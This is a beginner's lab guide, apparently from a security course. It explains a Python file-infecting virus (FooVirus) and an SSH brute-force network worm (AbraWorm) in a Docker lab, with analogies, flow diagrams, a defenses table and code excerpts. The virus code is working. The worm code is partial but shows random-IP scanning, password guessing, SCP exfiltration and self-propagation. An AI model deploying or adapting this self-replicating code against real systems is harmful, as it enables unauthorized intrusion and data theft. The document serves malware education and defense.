# 🎓 Beginner-Friendly Guide to Experiment 22: Computer Viruses & Worms

Welcome! This document explains **everything** happening in Experiment 22 in plain, simple English. Discover how self-replicating computer viruses work, how network worms spread autonomously over SSH, and why these two types of malware are fundamentally different from each other.

---

## 💡 1. The Real-World Analogy (What is Happening Here?)

### FooVirus — The Photocopier Virus

Imagine a contagious sheet of paper that, whenever it enters a copy machine, photocopies *itself* at the top of every other document in the tray. Your original documents still exist — but now they all start with the contagious sheet. The next person who uses those documents takes the contagious sheet to a new copy machine and the process repeats.

That's exactly what **FooVirus.py** does:
- It reads its own source code (the contagious sheet)
- Finds every `.foo` file in the folder (the copy machine tray)
- Writes itself at the top of each file (photocopies itself there)
- The original `.foo` code is still there — just commented out below

### AbraWorm — The Traveling Burglar

Imagine a burglar who:
1. Randomly dials phone numbers until someone answers (SSH brute force)
2. Breaks in if the door code is weak (weak password)
3. Searches every drawer for documents with the word "abracadabra" on them (grep)
4. Photographs those documents and mails them to their accomplice (SCP exfiltration)
5. Leaves a copy of their own lockpick kit in the house (deposits worm copy)
6. Then picks up the phone again and dials another random number (infinite loop)

That's **AbraWorm.py** — a fully autonomous network worm that never stops scanning.

---

## 🔍 2. "What Thing Is What?" (Glossary of Key Terms)

| Term | What It Means in Simple Words |
| :--- | :--- |
| **Computer Virus** | Malware that attaches to or modifies existing files and replicates *locally* when those files are executed. Needs a "host file" to ride in. |
| **Computer Worm** | Self-contained malware that replicates *across a network* autonomously, without needing a host file. Spreads under its own power. |
| **Self-Replication** | The ability of a program to make copies of itself — the defining trait of both viruses and worms. |
| **`glob` module** | A Python library that finds files matching a pattern (e.g., `*.foo`). FooVirus uses it to locate all infectable files. |
| **`sys.argv[0]`** | In Python, `sys.argv[0]` is the name/path of the currently running script. FooVirus reads itself through this to get its own source code. |
| **SSH (Secure Shell)** | An encrypted remote login protocol. Runs on port 22. AbraWorm uses it to log into remote machines. |
| **Brute Force** | Trying many username/password combinations until one works. AbraWorm synthesizes credentials algorithmically and tries them one by one. |
| **Paramiko** | A pure-Python SSH library that lets Python programs open SSH sessions, run commands, and transfer files — all programmatically. |
| **SCP (Secure Copy Protocol)** | A file transfer protocol that runs over SSH. AbraWorm uses it to both *download* files from victims and *upload* itself. |
| **`grep -ls abracadabra *`** | A shell command that lists files containing the string `abracadabra`. AbraWorm runs this on each victim to find "sensitive" target files. |
| **Exfiltration** | Secretly stealing/copying data from a target machine and sending it to the attacker. AbraWorm exfiltrates `abracadabra` files via SCP. |
| **C2 (Command & Control)** | A server the attacker controls where stolen data is collected. In AbraWorm, this is the exfiltration destination (`yyy.yyy.yyy.yyy`). |
| **Payload** | The malicious action a piece of malware performs beyond just spreading (e.g., deleting files, encrypting data, stealing credentials). |
| **Propagation Vector** | The channel through which a worm spreads. AbraWorm's vector is SSH (port 22). |

---

## 🏗️ 3. Lab Architecture & Communication Flow

```text
+------------------------------------------------------------------+
|               Docker Bridge Network: lab_net (10.0.0.0/24)       |
|                                                                  |
|  +-----------------------+    SSH Port 22    +------------------+ |
|  |     worm_node         |                   |   victim_node    | |
|  |     10.0.0.3          |                   |   10.0.0.8       | |
|  |                       |                   |                  | |
|  |  AbraWorm.py running  |──── SSH Probe ───▶|  OpenSSH server  | |
|  |  ┌───────────────┐    |                   |  ┌────────────┐  | |
|  |  │ Generate IP   │    |──── Userauth ────▶|  │ Auth check │  | |
|  |  │ Try user:pass │    |                   |  └────────────┘  | |
|  |  │ grep abra...  │    |─── grep + SCP ───▶|  secret1.txt    | |
|  |  │ SCP get files │◀───|───── SCP GET ─────|  data.txt       | |
|  |  │ SCP put self  │    |───── SCP PUT ─────▶|  AbraWorm.py ← | |
|  |  │ Loop forever  │    |                   |   DEPOSITED!    | |
|  |  └───────────────┘    |                   +------------------+ |
|  +-----------------------+                                        |
|                                                                  |
|  Also:  worm_node ──── SCP GET ────▶ exfiltration_host (yyy...)  |
+------------------------------------------------------------------+
```

---

## ⚙️ 4. FooVirus: Step-by-Step Infection Flow

### How FooVirus.py Infects `.foo` Files

```text
Step 1:  Python loads FooVirus.py and starts executing it
         ↓
Step 2:  virus_code = open(sys.argv[0]).readlines()[:37]
         → Reads own first 37 lines (the virus body)
         ↓
Step 3:  for filename in glob.glob("*.foo"):
         → Finds ALL .foo files in the current directory
         ↓
Step 4:  For each .foo file:
         contents = open(filename).readlines()
         ↓
Step 5:  if virus_code[0] not in contents[0]:  → not yet infected
         → open(filename, "w") for writing
         → write virus source (37 lines) at TOP
         → write "# " + each original line (commented out)
         ↓
Step 6:  File is now infected:
         [Virus code lines 1-37]
         [# original line 1]
         [# original line 2]
         [# ...]
         ↓
Step 7:  When user runs infected file → virus code runs first
         → infects any .foo neighbors again → cycle continues
```

### Why Commenting-Out Matters

FooVirus comments out the original code with `#` so:
- The file still *appears* to work (user sees expected output)
- The virus is hidden at the top and executes first every time
- This mimics how real viruses stay stealthy by not immediately breaking the host

---

## ⚙️ 5. AbraWorm: Step-by-Step Propagation Flow

```text
AbraWorm.py Main Loop (infinite):
─────────────────────────────────
┌─ Generate random IP: xxx.xxx.xxx.xxx
│
├─ Generate username (algorithmic synthesis)
│
├─ Generate password (algorithmic synthesis)
│
├─ Try SSH: paramiko.SSHClient().connect(ip, user, password)
│    │
│    ├── FAIL (99.999% of internet hosts) → continue loop
│    │
│    └── SUCCESS →
│         │
│         ├── Run: ssh.exec_command("ls")
│         │    → Get list of files on victim
│         │
│         ├── Run: ssh.exec_command("grep -ls abracadabra *")
│         │    → Find files containing target keyword
│         │
│         ├── For each found file:
│         │    SCP.get(file) → download to worm_node
│         │    SCP.get(file) → upload to exfiltration server
│         │
│         └── SCP.put(sys.argv[0]) → deposit AbraWorm.py on victim
│              → Victim now also runs AbraWorm!
│
└─ Loop again from start (never stops)
```

---

## 💻 6. Code Breakdown

### `FooVirus.py` — Core Mechanism

```python
import glob, sys

# Step 1: Read the virus's own source code
with open(sys.argv[0]) as self_file:
    virus_code = self_file.readlines()[:37]  # First 37 lines = virus body

# Step 2: Find all .foo files in the current directory
for filename in glob.glob("*.foo"):
    with open(filename) as f:
        contents = f.readlines()

    # Step 3: Skip if already infected (first line matches virus)
    if virus_code[0] in contents:
        continue

    # Step 4: Overwrite with virus + commented original
    with open(filename, 'w') as f:
        f.writelines(virus_code)         # prepend virus code
        for line in contents:
            f.write("# " + line)         # comment out original
```

### `AbraWorm.py` — SSH Propagation Core

```python
import paramiko, scp, sys, random

def generate_ip():
    # Synthesizes random-ish IP addresses
    return f"{random.randint(1,254)}.{random.randint(1,254)}..."

def synthesize_username():
    # Generates usernames algorithmically (not truly random)
    ...

while True:                              # Never stops!
    ip = generate_ip()
    user = synthesize_username()
    password = synthesize_password()

    try:
        ssh = paramiko.SSHClient()
        ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        ssh.connect(ip, username=user, password=password, timeout=5)

        # Search for target files
        _, out, _ = ssh.exec_command("grep -ls abracadabra *")
        targets = out.read().decode().split()

        # Exfiltrate matching files
        with scp.SCPClient(ssh.get_transport()) as s:
            for f in targets:
                s.get(f)                 # download file from victim

        # Upload self to victim (propagate!)
        with scp.SCPClient(ssh.get_transport()) as s:
            s.put(sys.argv[0])           # deposit worm copy

        ssh.close()
    except:
        pass                             # failed connection → try next IP
```

---

## 🛡️ 7. Defenses Against Viruses & Worms

| Defense | How It Protects | Defeats Which Threat |
| :--- | :--- | :--- |
| **Antivirus Signatures** | Matches file content against known malicious byte patterns | FooVirus (virus body recognized) |
| **File Integrity Monitoring** | Alerts when files change unexpectedly | FooVirus (detects .foo modifications) |
| **SSH Key Authentication** | Disables password auth — only accept cryptographic keys | AbraWorm (brute force fails entirely) |
| **fail2ban / DenyHosts** | Blocks IPs after N failed SSH attempts | AbraWorm (IP banned after 3–5 tries) |
| **Firewall: block port 22** | Prevents SSH connections from unknown sources | AbraWorm (cannot reach victim) |
| **Principle of Least Privilege** | Victim user can't read sensitive files | AbraWorm (grep finds nothing useful) |
| **Python not installed on target** | Worm cannot run its own payload | AbraWorm (propagation fails) |

---

## 📊 8. Expected Results & Verification

| Action | Command | What You Observe |
| :--- | :--- | :--- |
| **Run FooVirus** | `python3 FooVirus.py` | Banner printed, all .foo files modified |
| **Inspect infection** | `head -5 program1.foo` | First 5 lines are virus code, not original |
| **Run infected file** | `python3 program1.foo` | Virus banner again + re-infects any new .foo |
| **AbraWorm probe** | `python3 AbraWorm.py` | Rapidly prints "Trying password X for user Y at IP Z" |
| **Successful infection** | Wait for a known-good target | Prints "connected", "files of interest", "SCP put" |
| **Verify worm deposit** | `ls /root/` on victim | `AbraWorm.py` now present on victim |

---

## 🔎 9. Virus vs. Worm: Key Differences

| Property | FooVirus | AbraWorm |
| :--- | :--- | :--- |
| **Needs host file?** | ✅ Yes — requires `.foo` files | ❌ No — self-contained |
| **Spreads over network?** | ❌ No — local filesystem only | ✅ Yes — SSH across internet |
| **Replication trigger?** | User executes infected file | Autonomous — runs forever |
| **Payload** | Print message + reinfect | Exfiltrate data + propagate |
| **Detection difficulty** | Easy (antivirus) | Harder (encrypted SSH) |
| **Real-world analogs** | ILOVEYOU, CIH, Melissa | Morris Worm, Mirai, WannaCry |

---

## 🌟 Summary Checklist

- ✅ **FooVirus** is a self-replicating virus: it reads its own code and prepends it to every `.foo` file using Python's `glob` and file I/O
- ✅ **AbraWorm** is a network worm: it loops infinitely, brute-forcing SSH, searching for target data, exfiltrating it via SCP, and depositing itself on victims
- ✅ A **virus** needs a host file; a **worm** spreads autonomously over a network
- ✅ **Paramiko** is the Python SSH library that powers AbraWorm's propagation
- ✅ **Password-based SSH** is the vulnerability AbraWorm exploits — key-only auth defeats it entirely
- ✅ **Exfiltration** means stealing data by copying it to a server the attacker controls
- ✅ AbraWorm is mostly harmless in practice because its credential synthesis won't guess real passwords — but it demonstrates exactly how real worms like Mirai worked
